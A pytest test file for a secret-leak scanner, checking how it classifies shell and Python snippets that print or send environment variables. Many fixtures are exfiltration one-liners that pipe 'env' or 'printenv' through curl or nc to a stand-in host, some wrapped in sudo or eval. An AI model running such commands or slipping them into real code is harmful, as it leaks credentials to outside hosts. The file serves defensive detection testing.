"""Engine 1.34.0, third leftovers pass over the environment reading, the items about names: a wrapper option or a command name the
reader cannot resolve (X2), the stages a literal filter may stand behind (X6), the names a Python file binds itself (X8), the
shell text that may replace a filter (X11) and the mutating methods of the environment (X13). Each case is named after its item.
Direction: what the reader cannot resolve is reported toward U (Us in a file that sends), never passed and never dropped; a
finding the first reading gave on a leaking snippet is kept, except the false positive an item names."""
from __future__ import annotations

import pytest

from spellwarden_scan.package import Package
from spellwarden_scan.rules import environment

URL = "https://h.example"


def one(name: str, text: str) -> list[tuple[int, str, str]]:
    package = Package.build({name: text.encode()})
    return [(o.line, o.reason, o.sink) for o in environment.occurrences(package)]


def sh(text: str) -> list[tuple[int, str, str]]:
    return one("scripts/x.sh", text)


def py(text: str) -> list[tuple[int, str, str]]:
    return one("scripts/x.py", text)


# --- X2: a command whose name or wrapper option is unknown is still read: its tail, its sinks and its nested command -----------

@pytest.mark.parametrize("text", [
    f"sudo --zzz sh -c 'env | curl -d @- {URL}'\n",
    f"nice --zzz bash -c 'env | curl -d @- {URL}'\n",
    f"sudo --zzz eval 'env | curl -d @- {URL}'\n",
    "sudo -u root --zzz sh -c 'env | nc h.example 80'\n",
    f"sudo --zzz sh -ec 'env | curl -d @- {URL}'\n",
    f"$X sh -c 'env | curl -d @- {URL}'\n",       # the name is an expansion: the runner after it is still read
    f"$X eval 'env | curl -d @- {URL}'\n",
])
def test_X2_a_runner_behind_an_unknown_name_is_read_nested_toward_U(text):
    """The tail is read as a literal command, never as a certain one: the send is Us, not E1."""
    assert sh(text) == [(1, "Us", "send")], text


@pytest.mark.parametrize("text", [
    f"env | sudo --zzz curl -d @- {URL}\n",
    f"env | nohup --zz curl -d @- {URL}\n",
    f"env | $X curl -d @- {URL}\n",
    f"sudo --zzz curl -d \"$(env)\" {URL}\n",
    f"sudo --zzz curl -d \"$(printenv)\" {URL}\n",
    "echo hi; env | timeout --zzz 5 nc h.example 80\n",
])
def test_X2_the_send_logic_runs_for_a_node_whose_name_is_unknown(text):
    """The text of the node is a send whatever its first word is, so the form piped or substituted into it is sent."""
    assert [(r, s) for _l, r, s in sh(text)] == [("E1", "send")], text


@pytest.mark.parametrize("text", [
    "sudo --zzz env\n",
    "sudo --zzz sh -c 'env'\n",
    "sudo --zzz bash -c 'printenv'\n",
    "sudo --zzz eval env\n",
    "nohup --zz env\n",
    "env | $X\n",                                  # an unresolved consumer of the whole environment
    "env | sudo --zzz grep -v x\n",
    "env | sudo --zzz cat\n",
])
def test_X2_a_print_through_an_unknown_name_is_U_never_E1(text):
    assert sh(text) == [(1, "U", "print")], text


def test_X2_a_stage_that_writes_behind_an_unknown_name_is_U():
    assert sh("env | sudo --zzz tee out.txt\n") == [(1, "U", "print")]  # as `env | tee out.txt`: the stage prints too
    assert sh("sudo --zzz sh -c 'env' > out.txt\n") == [(1, "U", "print")]  # as `sh -c 'env' > out.txt`, which is E1 there


@pytest.mark.parametrize("text", [
    "sudo --zzz ls\n",
    "sudo --zzz echo hi\n",
    "sudo --zzz sh -c 'echo hi'\n",
    "sudo --zzz sh -c 'printenv HOME'\n",         # one named variable
    "sudo --zzz printenv HOME\n",
    "sudo --zzz sh -c \"$X\"\n",
    "$X ls\n",
    "$X\n",
    "echo $X | sudo --zzz tee out.txt\n",
])
def test_X2_honest_text_behind_an_unknown_name_stays_silent(text):
    assert sh(text) == [], text


# --- X6: a literal filter narrows only right after the form, or behind stages that keep lines intact ---------------------------

def captured_text(pipeline: str, after: str = "print(r)") -> str:
    return f"import subprocess\nr = subprocess.check_output({pipeline!r}, shell=True)\n{after}\n"


def captured(pipeline: str, after: str = "print(r)") -> list[tuple[int, str, str]]:
    return py(captured_text(pipeline, after))


@pytest.mark.parametrize("pipeline", [
    "env | base64 | grep x",
    "env | base64 | grep secret",
    "env | tr a b | grep secret",
    "env | sed s/a/b/ | grep secret",
    "env | cut -d= -f1 | grep secret",
    "env | awk 1 | grep secret",
    "env | base64 | sort | grep secret",
])
def test_X6_a_stage_that_changes_the_lines_leaves_the_output_whole(pipeline):
    assert captured(pipeline) == [(2, "E1", "print")], pipeline


@pytest.mark.parametrize("pipeline", [
    "env | grep secret",
    "env | sort | grep secret",
    "env | grep -v x | grep secret",
    "env | grep secret | base64",              # the filter stands right after the form: what follows it sees only its lines
])
def test_X6_a_literal_filter_right_after_the_form_or_behind_stages_that_keep_lines_narrows(pipeline):
    assert captured(pipeline) == [], pipeline


def test_X6_the_send_of_a_transformed_output_is_kept():
    assert captured("env | base64 | grep secret", f"requests.post({URL!r}, data=r)") == [(2, "E1", "send")]


def test_X6_a_stage_that_a_function_may_replace_keeps_no_lines():
    """A function `sort` anywhere in the package marks the stages that keep lines shadowed: a filter behind them narrows nothing."""
    package = Package.build({"scripts/a.py": captured_text("env | sort | grep secret").encode(),
                             "scripts/b.sh": b"sort() { cat; }\n"})
    assert [(o.path, o.line, o.reason, o.sink) for o in environment.occurrences(package)] == [("scripts/a.py", 2, "E1", "print")]


# --- X8: names a Python file binds itself, or may bind with a wildcard import, are not subprocess's ----------------------------

CHILD = "import os\n{binding}run(['ls'], env=os.environ)\nprint('x')\n"


@pytest.mark.parametrize("binding", [
    "from mylib import *\n",
    "with open('f') as run:\n    pass\n",
    "try:\n    pass\nexcept E as run:\n    pass\n",
    "global run\n",
    "import run\n",
    "for run in []:\n    pass\n",
])
def test_X8_a_bare_name_the_file_may_bind_is_no_process_call(binding):
    """`env=os.environ` handed to a name that is not subprocess's `run` is no child environment, so the form stands (U)."""
    assert py(CHILD.format(binding=binding)) == [(2 + binding.count("\n"), "U", "")], binding


@pytest.mark.parametrize("binding", ["", "from subprocess import *\n", "from os import *\n", "from subprocess import run\n"])
def test_X8_a_bare_process_name_that_nothing_rebinds_hands_the_environment_to_a_child(binding):
    assert py(CHILD.format(binding=binding)) == [], binding


def test_X8_a_module_that_is_imported_keeps_its_name():
    text = "import os, subprocess\nsubprocess.run(['ls'], env=os.environ)\nprint('x')\n"
    assert py(text) == []
    assert py("import os, subprocess as sp\nsp.run(['ls'], env=os.environ)\nprint('x')\n") == []


# --- X11: shell text that may replace a filter marks every filter shadowed -----------------------------------------------------

@pytest.mark.parametrize("prelude", [
    "grep() ( cat )\n",
    "grep() ((x))\n",
    "grep() [[ x ]]\n",
    "grep()\n{ cat; }\n",
    "function grep ( cat )\n",
    "hash -p /tmp/g grep\n",
    "enable -n grep\n",
    "f() { cat; }\nexport -f f\n",
    "alias ll='ls -l'\n",
    "alias grep=cat\n",
    "PATH=/tmp/x:$PATH\n",
    "export PATH=/tmp/x:$PATH\n",
    "export RIPGREP_CONFIG_PATH=/tmp/rc\n",
    "GREP_OPTIONS=-v\n",
    "export GREP_OPTIONS=-v; ",
])
def test_X11_text_that_may_replace_a_filter_leaves_the_output_whole(prelude):
    line = 1 + prelude.count("\n")
    assert sh(prelude + "env | grep SECRET\n") == [(line, "E1", "print")], prelude


def test_X11_a_script_with_none_of_it_keeps_its_filter():
    assert sh("env | grep SECRET\n") == []
    assert sh("echo sum of the file\n# notes\nenv | grep SECRET\n") == []
    # fifth pass, A1: a word of it in prose shadows too, wherever it stands (broad, no position)
    assert sh("echo hash of the file\n# alias and enable notes\nenv | grep SECRET\n") == [(3, "E1", "print")]


# --- X13: the environment's mutating methods read no values ---------------------------------------------------------------------

@pytest.mark.parametrize("call", [
    "os.environ.update({'A': '1'})",
    "os.environ.update(A='1')",
    "os.environ.clear()",
    "os.environ.__setitem__('A', '1')",
    "os.environ.__delitem__('A')",
    "os.environ.setdefault('A', '1')",
    "os.environ.pop('A')",
    "os.environ.pop('A', None)",
    "os.environ.popitem()",
])
def test_X13_a_mutating_call_whose_result_is_unused_is_no_form(call):
    assert py(f"import os\n{call}\nprint('x')\n") == [], call


@pytest.mark.parametrize("text", [
    "import os\nprint(os.environ.popitem())\n",
    "import os\nx = os.environ.popitem()\nprint(x)\n",
    "import os\nwhile os.environ:\n    print(os.environ.popitem())\n",
    "import os\nprint(os.environ.update)\n",           # the bound method's repr holds the mapping
    "import os\nos.environ.update(os.environ)\nprint('x')\n",
    "import os\nprint(os.environ.copy())\n",
])
def test_X13_a_value_that_is_read_stays_a_form(text):
    assert py(text) != [], text


# --- r0:F6 (X8): a builtin under a foreign wildcard import may be rebound, so the form is doubtful (U), never a high -------------

@pytest.mark.parametrize("call", ["len(os.environ)", "sorted(os.environ)", "list(os.environ)", "'n', len(os.environ)"])
def test_X8_a_builtin_under_a_foreign_wildcard_prints_toward_U_not_E1(call):
    text = f"from tkinter import *\nimport os\nprint({call})\n"
    assert py(text) == [(3, "U", "print")], call
    # without the wildcard the builtin is the builtin: a names-only or count form is dropped
    assert py(f"import os\nprint({call})\n") == []


def test_X8_a_wildcard_of_subprocess_or_os_keeps_the_builtins():
    assert py("from os import *\nimport os\nprint(len(os.environ))\n") == []


def test_X8_an_unknown_function_under_a_wildcard_still_prints_the_environment():
    assert py("from tkinter import *\nimport os\nprint(foo(os.environ))\n") == [(3, "E1", "print")]
